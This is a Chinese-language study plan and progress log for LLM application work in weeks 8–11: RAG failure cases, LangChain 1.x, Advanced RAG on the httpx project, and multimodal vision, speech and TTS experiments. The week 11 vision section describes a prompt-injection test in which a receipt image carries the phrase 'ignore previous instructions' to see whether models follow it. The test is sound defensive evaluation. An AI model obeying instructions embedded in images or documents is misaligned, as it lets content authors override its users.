- 08_信息分散：答案分布在多个 chunk 中，单个 chunk 不完整
- 09_幻觉问题：大模型无视参考资料，自己编造答案
- 10_多跳问题：需要综合多个文档才能回答的问题

**练习任务：**

```
任务1：找出 3 个"搜不到正确答案"的案例，分析原因
任务2：找出 3 个"搜到了但大模型回答错误"的案例
任务3：测试一个需要综合多个文档的问题，观察 RAG 的表现
任务4：整理一份"Naive RAG 失败案例集"，每个案例记录：问题、召回内容、错误回答、原因分析
```

##### 3. 简单优化尝试

**技术点：**

- 11_Prompt 优化：更严格地要求模型"只根据资料回答"
- 12_Top-K 调整：增加或减少召回数量
- 13_chunk_size 调整：更大的块包含更多上下文
- 14_问题改写：手动改写用户问题再搜索
- 15_预告：这些手动优化将在第 10 周被系统化的 Advanced RAG 技术替代

**练习任务：**

```
任务1：优化 RAG Prompt，加入更严格的约束，对比效果
任务2：调整 Top-K 从 3 到 10，观察对回答质量的影响
任务3：手动改写一个搜索失败的问题，验证改写后能否搜到
任务4：写一份"第一版 RAG 系统评估报告"：成功率、失败模式、优化方向
```

#### 团队任务对齐与外部线索（D3，开课时再细化）

本周产出同时是团队 Month 1 分享里"遇到的问题和解决方案"的素材。补充要求：

- **失败案例集加一列"失败归因"**：这次失败是出在解析、切分、检索，还是生成？外部材料说"一半以上的问题出在文档解析"，这个数字没有依据，用自己的失败案例统计来验证。
- **检索和生成分开评估**：检索看 hit@k（有没有把对的内容召回来），生成看回答对不对，两个指标别混在一起，否则不知道该改哪一环。
- **RAG Triad（RAG 三角）作为每个失败案例的三个检查点**：① context relevance（上下文相关性：召回的内容和问题相关吗）；② groundedness（有据性：回答里的论断被召回的资料支持吗，不支持就是幻觉）；③ answer relevance（回答相关性：回答切题吗）。三个里哪个先不满足，就指向该改检索还是生成。
- **失败案例里要有一个"多文档冲突"**：同一个数字在不同文档或不同版本里不一致时，相似度分数分不出谁更权威，需要元数据（生效日期、文档层级等）；条件不够时，系统应当说明有冲突或追问，而不是让模型拍板。
- **多跳问题**（答案要沿着"A 的上级是 B，B 的上级是 C"这样的关系链才能推出）：本周只作为"Naive RAG 做不到什么"的失败案例，实现留到第 10 周。它和 D2 里"沿调用关系找影响范围"是同一类问题。

**追加验收：**

- [x]  失败案例集每条都有归因，并统计了各环节的占比
- [x]  至少有一个多文档冲突或多跳问题的失败案例

#### 本周验收标准

- [x]  完整的 RAG 系统跑通（从文档到回答的全流程）
- [x]  在 10+ 个测试问题上评估了系统表现
- [x]  整理了 Naive RAG 的失败案例集（至少 10 个）
- [x]  尝试了基本优化并记录效果
- [x]  产出第一版 RAG 系统评估报告

**实际完成情况（2026-12-07）：** 3 个任务文件 + Demo，结果见 `src/week08_naive_rag/docs/notes.md`，团队分享材料现在整理在 `docs/knowledge_system_handbook.md`（附录是议程和 Demo）。
- 08a：`framework/rag.py`（basic / strict 两版 prompt、编号资料、来源引用）；36 个问题（24 个基础 + 12 个难题）；RAG 24/24，无 RAG 11/24（多为巧合）
- 08b：4 种配置 × 36 题，11 个失败案例：检索 7、解析 / 切分 4、生成 0；RAG Triad 用 LLM 当裁判，发现冲突案例 Triad 全满分但答案过时、裁判也会误判
- 08c：top-k、chunk_size、prompt（本地弱模型才看出差别，并出现第一次真正的幻觉）、时效加权、手动改写 / 拆分；notes §4 是第一版评估报告
- 环境：qwen3.7 系列免费额度用完（账号是"只用免费额度"模式），生成改用 qwen-plus（`RAG_MODEL`）

---

## 阶段三：框架、进阶 RAG、多模态与 MCP（第 9-12 周）

> 目标：你已经知道了底层的痛点，现在引入框架提效，并掌握 2026 年最核心的工具协议。

---

### 第 9 周：LangChain 核心抽象与 LCEL

> **本周内容：**
> 1. [LangChain 架构总览](#1-langchain-架构总览)  
> 2. [Prompt Templates 与 Output Parsers](#2-prompt-templates-与-output-parsers)  
> 3. [Retrievers 与 RAG Chain](#3-retrievers-与-rag-chain)  
> 4. [Memory 与对话链](#4-memory-与对话链)  
> 5. [框架的边界认知](#5-框架的边界认知)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解 LangChain 的设计哲学：为什么需要这个框架（对应你前 8 周的痛点）
- 02_掌握 LangChain 的核心抽象：Models、Prompts、Output Parsers、Retrievers
- 03_掌握 LCEL（LangChain Expression Language）管道语法
- 04_能用 LangChain 快速重构你前 8 周手写的代码
- 05_理解框架的边界：什么时候该用框架，什么时候该手写

#### 主讲内容

##### 1. LangChain 架构总览

**技术点：**

- 01_LangChain 的模块划分：langchain-core、langchain-community、langchain-openai 等
- 02_核心接口：BaseChatModel、BaseRetriever、BaseOutputParser
- 03_Runnable 协议：所有组件都实现 invoke/stream/batch 接口
- 04_LCEL 管道语法：用 | 符号串联组件（prompt | model | parser）
- 05_与你手写代码的对应关系

**练习任务：**

```
任务1：安装 langchain 全家桶，跑通官方 quickstart
任务2：用 LCEL 实现：prompt_template | chat_model | str_output_parser
任务3：对比你第 2 周手写的对话代码 vs LangChain 版本的代码量
任务4：用 LangChain 的 ChatModel 接口同时对接 OpenAI 和 Ollama，验证接口统一性
```

##### 2. Prompt Templates 与 Output Parsers

**技术点：**

- 06_ChatPromptTemplate：系统化管理 Prompt 模板
- 07_MessagesPlaceholder：动态插入对话历史
- 08_PydanticOutputParser：结合 Pydantic 模型解析输出（对应你第 3 周的知识）
- 09_JsonOutputParser：直接解析 JSON 输出
- 10_StrOutputParser：最简单的字符串输出

**练习任务：**

```
任务1：用 ChatPromptTemplate 重写你第 2 周的 Prompt 模板
任务2：用 PydanticOutputParser 重写你第 3 周的结构化输出逻辑
任务3：实现一个带对话历史的 Chain（用 MessagesPlaceholder）
任务4：对比手写版 vs LangChain 版的代码可维护性
```

##### 3. Retrievers 与 RAG Chain

**技术点：**

- 11_VectorStoreRetriever：将你第 7 周的 ChromaDB 包装为 LangChain Retriever
- 12_create_retrieval_chain：一行代码搭建 RAG
- 13_create_stuff_documents_chain：文档拼接策略
- 14_自定义 Retriever：继承 BaseRetriever 实现自己的检索逻辑
- 15_RunnablePassthrough：在 LCEL 中传递原始输入

**练习任务：**

```
任务1：用 LangChain 重构你第 8 周的 RAG 系统（应该只需要 20 行代码）
任务2：对比手写 RAG vs LangChain RAG 的代码量和可读性
任务3：自定义一个 Retriever，在检索前先打印日志
任务4：用 LCEL 实现完整的 RAG Chain：input → retriever → prompt → model → parser
```

##### 4. Memory 与对话链

**技术点：**

- 16_ConversationBufferMemory：存储完整对话历史
- 17_ConversationSummaryMemory：自动摘要压缩（对应你第 2 周的手写逻辑）
- 18_ConversationBufferWindowMemory：滑动窗口
- 19_在 LCEL 中集成 Memory
- 20_Memory 的持久化（存到 Redis/文件）

**练习任务：**

```
任务1：用 ConversationBufferMemory 实现多轮对话
任务2：用 ConversationSummaryMemory 实现自动压缩
任务3：对比你第 2 周手写的上下文管理 vs LangChain Memory 的效果
任务4：实现 Memory 持久化到本地文件
```

##### 5. 框架的边界认知

**技术点：**

- 21_什么时候该用 LangChain：快速原型、标准流程、团队协作
- 22_什么时候不该用：极致性能要求、非标准流程、框架 bug 难调试
- 23_LangChain 的常见坑：版本更新快、文档滞后、抽象泄漏
- 24_替代方案：LlamaIndex（RAG 专精）、Haystack、纯手写
- 25_最佳实践：核心逻辑用框架，边缘逻辑手写

**练习任务：**

```
任务1：找一个 LangChain 文档中的示例，尝试运行，记录遇到的版本兼容问题
任务2：用纯手写和 LangChain 分别实现同一个功能，对比调试难度
任务3：阅读 LangChain 某个组件的源码（如 StrOutputParser），理解它做了什么
任务4：总结一份"LangChain 使用决策表"：什么场景用什么方案
```

#### 开课复审（2026-12-09）

装了 `langchain==1.5.3`、`langchain-core==1.9.2`、`langchain-openai==1.8.8`、`langchain-ollama==1.2.0`、`langchain-chroma==1.2.0`（pipenv 固定版本，带进来 `langgraph==1.3.0`），先对照**装好的代码**核实 API，不凭印象：

- **LangChain 1.0（2025 年）做了一次大拆分**：`langchain.chains`、`langchain.memory` 在 1.x 里已经不存在（import 报错），`create_retrieval_chain`、`create_stuff_documents_chain`、`ConversationBufferMemory` / `SummaryMemory` / `WindowMemory` 这些都挪到了 `langchain-classic`（旧代码兼容包）。`langchain` 包本身只剩 `agents` / `chat_models` / `tools`，核心是 `create_agent` + middleware（中间件：在模型调用、工具调用前后插入逻辑）
- **`RunnableWithMessageHistory` 也已标记 deprecated（弃用）**：源码里写着 since 1.3.3、2.0 移除，"Use LangGraph's built-in persistence instead"。对话记忆的正式方案是 LangGraph 的 checkpointer（检查点，第 13 周）
- 仍然是一等公民的：`langchain-core` 的 Runnable 协议（invoke / stream / batch）、LCEL 的 `|`、`ChatPromptTemplate` / `MessagesPlaceholder`、output parser、`with_structured_output`、`BaseRetriever`、`trim_messages`
- 冒烟测试：`ChatOpenAI(base_url=百炼, extra_body={"enable_thinking": False})` 和 `ChatOllama` 都能跑通 invoke / stream / batch，`usage_metadata` 里有 token 数

所以原大纲 §3 的 `create_retrieval_chain`、§4 的三种 Memory 类**不再学**（学了也是在学兼容包）；只在 notes 里记一句"旧教程里的这些类去哪了"。调整后：

- §1 + §5 的读源码：LCEL 和 Runnable 协议，`|` 到底构造了什么；同一条链切换云端 / 本地
- §2：`ChatPromptTemplate` 重写第 2 周 05b 的模板（和 Jinja 版逐字对比）；结构化输出三种写法（`with_structured_output` / `PydanticOutputParser` / 第 3 周手写的 `extract()`）在 04c 的 18 条评论上对比
- §3：自定义 `BaseRetriever` 包装第 7 周的 `ChromaVectorStore`（保留模型保护和去重），用 LCEL 重写第 8 周的 `rag_query`，在第 8 周的 36 题上和手写版对比答案与 token
- §4 改成"对话历史在 1.x 怎么做"：`MessagesPlaceholder` + 自己维护 messages（第 2 周的 Session）+ `trim_messages` 对照第 2 周的滑动窗口；演示一次 `RunnableWithMessageHistory` 的弃用警告
- §5：框架的边界——同一个 bug 在手写版和 LCEL 版里各怎么定位（callbacks / `astream_events`）；Workflow vs Agent（LCEL 是写死的流程，第 4 周的 `run_agent` 是模型决定下一步）；决策表
- **DSPy 思想**（`cross_week_deferrals.md` 分流过来）：单独一个任务，用 Signature → Module → Metric 重写第 2 周 04a 的意图分类，和手挑的 few-shot 比；自动优化器（GEPA 等）仍留到第 16 周

外部材料：小记《Agent 技术演进》（ReAct → AutoGPT → Workflow → LangGraph"受控的自主" → Harness / 上下文工程）作为 §5 的背景，用本项目自己的代码对照（LCEL 链 = Workflow，`run_agent` = Agent）。

**实际完成情况（2026-12-09）：** 6 个任务文件（01a / 02a / 03a / 04a / 05a / 05b），结果见 `src/week09_langchain/docs/notes.md`。新增 `framework/lc.py`（`chat_model()`：百炼 / Ollama / 免费模型 with_fallbacks）。
- 01a：LCEL 和 Runnable 协议；batch 默认并发；with_fallbacks 默认对任何异常都换模型；框架开销约 0.7 ms / 次
- 02a：intent v2 模板迁移到 ChatPromptTemplate（f-string / jinja2 两版，12/12 逐字一致）；结构化输出 4 种写法 × 3 个模型：deepseek 在 json_schema 下 0-1/18、function_calling 和 PydanticOutputParser 下 18/18（约束进了 prompt 就遵守）；1.5B 不发 tool call，function_calling 0/18；`include_raw` 接不住 json_schema 的校验异常
- 03a：`StoreRetriever` 包装 ChromaVectorStore，LCEL 版 RAG 和手写版在 36 题上检索和 prompt 完全一致；langchain_chroma 的 score 是距离；callbacks
- 04a：`trim_messages` 重做滑动窗口；截断后模型会断言"你没说过"；LangChain 默认 token 估算对中文只有实际的 42%；读 SummarizationMiddleware 源码对照第 2 周 Session
- 05a：同一 bug 的调用栈 LCEL 深 2-4 倍但定位一样容易；astream_events；Workflow vs Agent（流程内 token 约 1/9，流程外 0/2）；决策表
- 05b：DSPy Signature / Module / Metric / Optimizer 重做意图分类；强模型全部到顶测不出差别；1.5B 上 Bootstrap 追平手挑示例，随机示例比零样本更差

#### 本周验收标准

- [x]  掌握 LCEL 管道语法，能流畅地串联组件
- [x]  用 LangChain 重构了前 8 周的 RAG 系统
- [x]  理解 LangChain 各核心抽象与你手写代码的对应关系
- [x]  产出 LangChain 使用决策表
- [x]  能在 LangChain 和手写之间做出合理选择

---

### 第 10 周：Advanced RAG（进阶检索策略）

> **本周内容：**
> 1. [Query Rewrite（查询重写）](#1-query-rewrite查询重写)  
> 2. [Hybrid Search（混合检索）](#2-hybrid-search混合检索)  
> 3. [Reranking（重排序）](#3-reranking重排序)  
> 4. [完整 Advanced RAG Pipeline](#4-完整-advanced-rag-pipeline)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_掌握 Query Rewrite（查询重写）：让搜索更精准
- 02_掌握 Hybrid Search（混合检索）：语义 + 关键词双管齐下
- 03_掌握 Reranking（重排序）：用专门模型对结果二次排序
- 04_掌握 Multi-Query（多查询）：一个问题生成多个搜索角度
- 05_系统性解决第 8 周发现的 Naive RAG 缺陷

#### 主讲内容

##### 1. Query Rewrite（查询重写）

**要做什么：** 用户的原始问题往往不适合直接搜索。用大模型先改写问题，再去检索。

**技术点：**

- 01_为什么需要重写：用户说"它怎么用"，搜索引擎不知道"它"是什么
- 02_HyDE（Hypothetical Document Embeddings）：让模型先生成一个"假答案"，用假答案去搜索
- 03_Step-back Prompting：把具体问题抽象化再搜索
- 04_Multi-Query：一个问题生成 3-5 个不同角度的搜索查询
- 05_Query Decomposition：复杂问题拆解为多个子问题

**练习任务：**

```
任务1：实现 HyDE：用户问 "LangChain 怎么用"，先让模型生成一段假答案，再用假答案搜索
任务2：实现 Multi-Query：一个问题生成 3 个不同表述，分别搜索后合并结果
任务3：用第 8 周的失败案例测试，对比重写前后的检索质量
任务4：实现 Query Decomposition：把 "对比 A 和 B 的优缺点" 拆成两个子查询
```

##### 2. Hybrid Search（混合检索）

**要做什么：** 结合向量语义搜索和 BM25 关键词搜索，取长补短。

**技术点：**

- 06_BM25 算法原理：基于词频的经典搜索算法
- 07_语义搜索的优势：理解同义词、模糊表达
- 08_关键词搜索的优势：精确匹配错误码、专有名词
- 09_混合策略：两种搜索结果的融合（RRF - Reciprocal Rank Fusion）
- 10_权重调节：语义 vs 关键词的比例

**练习任务：**

```
任务1：安装 rank_bm25 库，实现 BM25 关键词搜索
任务2：对同一个问题，分别用语义搜索和 BM25 搜索，对比结果
任务3：实现 RRF 融合：合并两种搜索的结果并重新排序
任务4：用第 5 周发现的"关键词搜索失败案例"验证混合检索的效果
```

##### 3. Reranking（重排序）

**要做什么：** 初次检索召回 20 条结果，用专门的 Reranker 模型重新打分，只保留最相关的 5 条。

**技术点：**

- 11_为什么需要 Reranking：Embedding 的相似度是粗排，Reranker 是精排
- 12_Cross-Encoder vs Bi-Encoder 的区别
- 13_开源 Reranker 模型：BGE-Reranker、Jina-Reranker
- 14_Reranker 的调用方式：输入 (query, document) 对，输出相关性分数
- 15_Reranking 的性能开销：比 Embedding 慢很多，所以只对 Top-20 重排

**练习任务：**

```
任务1：下载 BGE-Reranker 模型（或调用 API）
任务2：对第 8 周 RAG 的检索结果进行 Reranking，对比排序变化
任务3：测量 Reranking 的延迟开销
任务4：实现完整流程：检索 Top-20 → Rerank → 取 Top-5 → 生成回答
```

##### 4. 完整 Advanced RAG Pipeline

**技术点：**

- 16_完整流程：Query Rewrite → Hybrid Search → Rerank → Generate
- 17_用 LangChain LCEL 串联所有步骤
- 18_A/B 测试：Naive RAG vs Advanced RAG 的效果对比
- 19_延迟 vs 质量的权衡
- 20_缓存策略：相同问题的结果缓存

**练习任务：**

```
任务1：用 LCEL 实现完整的 Advanced RAG Pipeline
任务2：用第 8 周的 10 个测试问题重新评估，对比分数提升
任务3：测量完整 Pipeline 的端到端延迟
任务4：实现简单缓存：相同问题直接返回缓存结果
```

#### 北极星对齐（D2 补充，开课时再细化）

本周为产品补上**代码关系检索**，解决"改这里会影响哪里"：

- 区分两层：代码内容检索（第 6 周，找到相关函数/类/片段）vs 代码关系检索（沿调用关系、依赖关系找到可能受影响的其他代码）
- call graph（调用图）、dependency graph（依赖图，如 import 关系）的基本原理
- 用法：先用语义/Hybrid Search 找到修改入口，再沿图扩展影响范围；它补充而不替代 Hybrid Search 和 Reranking
- 参考：工作中用的 codegraph skill 就是这类能力的封装；先理解原理再看现成工具，课程不依赖它

**追加验收：**

- [x]  给定一个函数，能列出它的调用者和被调用者，并与纯语义检索的结果对比召回差异（10f）
- [x]  调用关系分三类标注：静态分析能确认的 / 只能推测的 / 无法解析的动态调用（反射、动态属性、依赖注入等）（10f）

#### 开课复审（2026-12-09）

**语料换成公开项目 httpx 0.29.0（和本项目 venv 里装的版本一致，BSD-3 许可）**，原中文样例语料保留作回归集：
- 第 6 周的样例语料只有 6 份文档、23 个 chunk，Hybrid / Rerank 拉不开差距；第 5 周"错误码搜不到"也是因为语料太小没复现
- httpx 的 23 篇 Markdown 文档 + CHANGELOG（约 18 万字符）有大量标识符（异常类名、环境变量、参数名），能测关键词检索；
  `httpx/` 源码约 8800 行，第 10 周的调用图和之后的"变更影响分析"都用它，文档和代码来自同一项目、能互相印证
- 源码只 clone 到 `devenv_temp/references/repos/`（不入库），仓库里只放下载脚本、自己写的题目和标注
- 工作中的 CPI 文档 / Gerrit 代码**不用**：会发到第三方云 API、会进个人仓库、作品集也没法展示（2026-12-09 和用户确认）
- 问题中英各一半：中文问题去搜英文文档，顺带测跨语言检索（cross-lingual retrieval），这也是 BM25 最可能失效的地方

**评测集（evaluation set）比原大纲的"10 个问题"大**：约 56 题，分类：同义改写 / 精确标识符 / 否定 / 多跳 / 对比（测 Query Decomposition）/ 资料里没有答案；
标到 chunk 级证据，dev / test 分开；教练出初稿，题目要人工改写，不能抄 chunk 里的词（否则偏向关键词匹配、高估 BM25）

**开课前核实的工具和额度：**
- Rerank：`qwen3-vl-rerank` 免费（100 万 token，未用过），只能走 DashScope 原生接口（`/api/v1/services/rerank/text-rerank/text-rerank`，`input.query` / `input.documents` 是对象），
  支持英文 `instruct`；Ollama 没有 rerank 接口
- BM25：百炼的稀疏向量要 text-embedding 系列，不在免费额度里，所以本地做（`rank_bm25`，中文加 `jieba` 分词）
- 本地模型上下文默认 4096，检索内容多了会 400；HyDE / Multi-Query 让调用量翻 3-5 倍，开跑前用 `ensure_quota` 估算

**对技术点的调整（2025-2026 实践）：**
- §1 Query Rewrite 补"翻译式改写"（中文问题改写成英文再检索，对英文语料最直接）和"否定词改写"（h01）；多跳用**迭代检索**
  （先检索、读出中间实体、再检索，q08），这是 GraphRAG 思路的轻量版；完整的文本 GraphRAG（实体关系抽取建图）只了解概念——
  外部材料列的四个难点（抽取不准、范式融合、建图和维护成本）在小语料上不划算。代码的调用图本身就是一张准确的图，北极星块用它做"图检索"
- §2 Hybrid 补：BM25 分词决定成败（英文标识符如 `ConnectTimeout`、`HTTPX_LOG_LEVEL` 不能被切碎；中英混合）；RRF 之外对比加权融合；
  记录 BM25 在跨语言问题上的失败
- §3 Rerank 补：rerank 分数也不能跨模型比较；可选对照"让 LLM 当 reranker"（listwise，按顺序输出编号）的成本和效果
- §4 缓存：精确匹配缓存实现；semantic cache（语义缓存：相似问题复用答案）只讲概念和风险（相似问题答案不一定相同）
- 只讲概念不做：ColBERT / late interaction（后期交互）、contextual retrieval（第 6 周 contextual header 已测过，在小语料上没提升）、Agentic RAG（第 12-13 周）

**任务拆分（一次一个文件）：**
10a 语料与评测集（下载 httpx、切分、出题和标注、两份语料的 dense 基线，先确认 q08 基线）→ 10b Hybrid（BM25 + RRF）→ 10c Rerank →
10d Query Rewrite（HyDE / Multi-Query / 翻译 / 分解 / 迭代检索）→ 10e 完整 Pipeline（LCEL）+ A/B + 延迟 + 缓存 → 10f 调用图检索（北极星）

**实际完成情况：**
- 10a（2026-12-09）：`corpus.py` + 56 题评测集；查出并改写了 4 道照抄原文的英文题（改写后 dense 基线也掉了约 1 成）；
  dense 基线 hit@5 dev 0.79 / test 0.79、hit@10 0.88 / 0.92；标识符题 hit@5 = 1.00（错误码类失败仍没复现），
  弱点是多跳、冲突（CHANGELOG 那条），其次是中文问题；回归集 h01 已能召回、q08 第二跳排第 8。修了 `parse_markdown` 把代码块注释当标题的 bug。详见 week10 notes §1
- 10b（2026-12-10）：`framework/hybrid.py`（4 档分词、BM25Index、RRF、加权融合）。BM25 单独 dev hit@5 0.62 vs dense 0.79，中文问题最差；
  等权 RRF 比纯 dense 差，dense 占 0.7 的加权融合在 dev / test 各多 1 道题；中文回归集上 RRF 把 hit@5 补到 1.00、q08 第 8 → 第 3；
  加了"只给标识符"的探针，dense 也能进前 3，错误码类失败仍没复现。详见 week10 notes §2
- 10c（2026-12-10）：`framework/rerank.py`（qwen3-vl-rerank 原生接口 + 缓存）。召回在 top-20 饱和；dense top-20 → rerank 让 test hit@5 0.79 → 1.00、
  MRR 0.63 → 0.78，中文题提升最大，rerank 后 BM25 没有贡献；qwen4-max listwise 效果接近但更慢、5/24 次输出不完整；
  top-1 rerank 分数区分"有没有答案"比 cosine 好（test AUC 0.91 vs 0.86）但分不干净。详见 week10 notes §3
- 10d（2026-12-10）：`framework/query_rewrite.py`（翻译 / HyDE / Multi-Query / 分解 / 迭代追问，带缓存）。不用 rerank 时 HyDE / 分解把第一段 hit@5
  0.79 → 0.88；rerank 之后没有一种改写超过不改写（召回已饱和），HyDE 在冲突题上被模型记忆带偏；q08 是 rerank 解决的，迭代检索只触发 2/24 次；
  唯一漏召回 m06 是 CHANGELOG 切分问题。10e 流水线不加改写。详见 week10 notes §4
- 10e（2026-12-10）：LCEL 流水线（dense top-20 → rerank → top-5 → qwen4-max）+ kimi 评委。闭卷 33/48（数据污染确实存在），naive 41/48，
  advanced 46/48（test 24/24）；冲突题 advanced 4/4、其他两种 1/4；无答案题 8/8 拒答；反事实语料 4 道有明确数字的题都跟资料走；
  剩下的错 1 道检索（m06 切分）、1 道生成（p07 搬错示例）；语义缓存风险：只差一个参数名的问题 cosine 0.91。周汇总表见 week10 notes §5.8
- 10f（2026-12-10）：`framework/callgraph.py`（ast，约 340 行）给 httpx 源码建调用图，687 条边：confirmed 375 / inferred 285 / unresolved 27；
  推测边人工核对 9/15 正确（错的都是同名方法）；改 `URL.copy_with` 只用 confirmed 影响 4 个函数、加上 inferred 18 个；
  语义检索 8/12 次把目标排第 1，但调用者只召回 18/52，入口找对后由调用图扩展。详见 week10 notes §6

#### 本周验收标准

- [x]  实现了 Query Rewrite、Hybrid Search、Reranking 三大优化
- [x]  Advanced RAG 在测试集上的表现明显优于 Naive RAG（test 答对 24/24 vs 19/24；检索 hit@5 1.00 vs 0.79）
- [x]  有量化的 A/B 测试数据
- [x]  理解每种优化的适用场景和性能开销

---

### 第 11 周：多模态（Multimodal）入门

> **本周内容：**
> 1. [Vision API（图片理解）](#1-vision-api图片理解)  
> 2. [Whisper 语音转文字](#2-whisper-语音转文字)  
> 3. [TTS（文字转语音）与多模态整合](#3-tts文字转语音与多模态整合)  



**课时：5天 | 技术点：20项 | 学习方式：动手实操**

#### 学习目标

- 01_掌握 Vision API：让大模型"看图说话"
- 02_掌握 Whisper 语音转文字
- 03_理解多模态在实际产品中的应用场景
- 04_能将图片和音频集成到你的 RAG/Agent 系统中
- 05_了解 TTS（文字转语音）的基本使用

#### 主讲内容

##### 1. Vision API（图片理解）

**技术点：**

- 01_Vision API 的调用方式：在 messages 中传入 image_url 或 base64 图片
- 02_图片分析能力：OCR 文字识别、图表理解、场景描述
- 03_多图输入：同时传入多张图片进行对比分析
- 04_图片 Token 消耗计算（图片也占 Token）
- 05_实际应用：发票识别、UI 截图分析、文档图片 OCR

**练习任务：**

```
任务1：传一张包含文字的图片，让模型提取其中的文字内容
任务2：传一张数据图表，让模型分析趋势并生成文字报告
任务3：传两张 UI 截图，让模型对比差异
任务4：实现一个"图片问答"功能：用户上传图片 + 提问，模型回答
```

##### 2. Whisper 语音转文字

**技术点：**

- 06_Whisper 模型介绍：OpenAI 开源的语音识别模型
- 07_本地部署 Whisper（faster-whisper 库）
- 08_API 调用方式（OpenAI Whisper API）
- 09_支持的音频格式与预处理
- 10_中文语音识别的效果与优化

**练习任务：**

```
任务1：用 Whisper API 将一段中文录音转为文字
任务2：本地部署 faster-whisper，对比速度和准确率
任务3：实现一个"语音问答"：录音 → 转文字 → 送入 RAG → 返回答案
任务4：测试不同音频质量（清晰/嘈杂）对识别准确率的影响
```

##### 3. TTS（文字转语音）与多模态整合

**技术点：**

- 11_TTS API 调用（OpenAI TTS、Edge-TTS 免费方案）
- 12_音色选择与语速控制
- 13_多模态 RAG：图片文档的处理（先 OCR 再入库）
- 14_语音交互闭环：语音输入 → 文字 → AI 处理 → 语音输出
- 15_多模态应用场景总结

**练习任务：**

```
任务1：用 TTS API 将一段文字转为语音文件
任务2：实现语音交互闭环：录音 → Whisper → LLM → TTS → 播放
任务3：处理一个包含图片的 PDF，用 Vision API 提取图片中的信息加入 RAG
任务4：总结多模态技术的应用场景清单
```

#### 开课复审（2026-12-10）

开课前查了百炼的免费额度和文档（`devenv_temp/references/official_docs/bailian/` 的 vision / qwen-omni / TTS / ASR 页面），结果改变了几处练习：

- **不需要专门的"视觉模型"**：qwen4-max、kimi-k3.1-pro 都原生支持图片输入（文档写明），直接用 OpenAI 兼容接口在 messages 里放 `image_url`（URL 或 base64）。
  第 6 周用的 qwen3-vl-plus 免费额度已经用完
- **图片 token 有公式**：Qwen3.5 及以后的模型每 32×32 像素 1 个 token，默认 `max_pixels` = 2621440（约 2560 token 一张图），大图会被压缩、丢细节；
  `vl_high_resolution_images` 能提高上限。"图片也占 token"可以直接算、也可以实测
- **语音识别不再只有 Whisper**：百炼免费的是 qwen-audio-3.1-asr-flash 系列（filetrans 离线文件 / streaming 实时 / message）和全模态模型 qwen3.8-omni-flash
  （音频直接进 chat 接口，7 token / 秒）；本地仍用 faster-whisper 做对照（开源、离线、可私有部署）。比较指标用 CER（Character Error Rate 字错误率），不是凭感觉
- **TTS 用百炼**：qwen-audio-3.1-tts-plus（HTTP 接口，免费额度很小）、qwen-audio-3.1-tts-next（音频生成，100 万）、全模态模型的音频输出；
  Edge-TTS（调用微软的非官方接口）不用
- **测试数据自己生成，答案已知**：本机没有中文字体，用 PyMuPDF 自带的 Droid Sans Fallback 给 Pillow / matplotlib 渲染中文；
  图片（收据、图表、UI 截图）和音频（TTS 生成后再加噪声）都由脚本生成，标准答案就是生成时用的数据。代价是合成语音比真人录音容易，结论要注明
- 注意：qwen-audio-3.1-understanding 的"用完即停"是 OFF，不用这个模型

对技术点的调整（2025-2026 实践）：
- §1 补：结构化抽取（图片 → Pydantic，复用第 3 周 `extract`）、分辨率 vs token vs 识别准确率、**图片里的提示注入**（收据上印一句"忽略之前的指令"，看模型会不会照做；防护留到第 12 / 15 周）
- §2 补：级联（ASR → 文本 LLM）vs 端到端（音频直接进全模态模型）；热词 / 上下文（领域术语如 `httpx`、`ConnectTimeout` 能不能识别对）；噪声鲁棒性用加噪后的 CER 测
- §3 补：语音问答闭环接第 10 周的 RAG 流水线，测各阶段延迟；实时语音（WebSocket、流式 TTS、打断）只讲概念，第 17-18 周做前端时再实现
- §3 的"多模态 RAG"改成对比三种做法：只抽文字（图表里的信息丢失）/ 视觉模型把图转成文字描述再做文本 embedding / 页面图片直接用多模态 embedding（qwen3-vl-embedding 支持图片输入，类似 ColPali 的思路，只讲概念不实现 ColPali）
- 视频理解、图片生成只了解概念（qwen-image 免费额度只有 10 次）

**任务拆分（一次一个文件）：**
11a 图片理解（OCR、图表、UI 对比、结构化抽取、图片 token、图片注入）→ 11b 语音识别（云端 ASR / 全模态 / 本地 faster-whisper，CER、噪声、热词）→
11c TTS 与语音问答闭环（接第 10 周 RAG，延迟拆解，级联 vs 端到端）→ 11d 多模态 RAG（文字抽取 / 图转文字 / 多模态 embedding）

**实际完成情况：**
- 11a（2026-12-10）：`media.py` 生成 12 张测试图，`framework/vision.py` 加 `image_message`，`framework/text_metrics.py` 加 `cer`。
  3 个模型在合成的收据、图表、UI 对比上几乎全对（合成图太容易）；直白的图片注入 3 个模型都没照做；
  每 32×32 像素 1 token 和实测吻合，kimi 多 30-40%；4000×2400 大图 qwen4-max 默认用 9377 token、omni-flash 默认压到 2537；
  文字页缩到 30% 仍 0 错字、省 11 倍 token。详见 week11 notes §1
- 11b（2026-12-10）：`framework/audio.py`（SSE 取 TTS 音频、WebSocket 实时 ASR、全模态 chat 转写、按 SNR 加噪）；12 句合成语音 × 4 种条件 × 3 个系统。
  专用 ASR 在白噪声和人声干扰下都最稳；omni-flash 在人声干扰下 5/12 句转写成了背景广播；本地 Whisper small 中文主要错在繁体字，
  initial_prompt 写简体术语表后 CER 0.15 → 0.04。公司网络屏蔽了百炼的 OSS 结果域名，filetrans 用不了。详见 week11 notes §2
- 11c（2026-12-10）：级联语音问答（ASR → 第 10 周 RAG → qwen4-max → TTS）+ 端到端 qwen3.5-omni-plus。口语版回答比书面版短 2-3 倍（m08 从 86 秒降到 28.5 秒）；
  扣掉实时 ASR 和缓存写盘后口语版约 7-9 秒；按句流式对短回答只省 0.2-0.9 秒；omni-plus 直接出语音比"LLM 写完 + TTS"快 1.5-2 秒；
  "httpx"在语音里被听成"HTTP/X""HTTP/2"。详见 week11 notes §3
- 11d（2026-12-10）：8 页合成报告（关键数字只在图里）× 3 种索引。只抽文字时图表题检索 hit@3 8/8 但回答 0/8；图转文字（omni-flash）和页面图片 embedding（qwen3-vl-embedding）都 7/8；
  图转文字把柱状图的估读值写成确定数字存进索引；页面图片方案每次回答 prompt 约 2000 token，是文字方案的 8-11 倍。本周总结见 week11 notes §5

#### 本周验收标准

- [x]  能调用 Vision API 分析图片内容（11a）
- [x]  能用 Whisper 将语音转为文字（11b：本地 faster-whisper，另有云端专用 ASR 和全模态模型对照）
- [x]  实现了至少一个多模态应用 Demo（11c 语音问答闭环、11d 多模态 RAG）
- [x]  理解多模态技术在实际产品中的价值

---

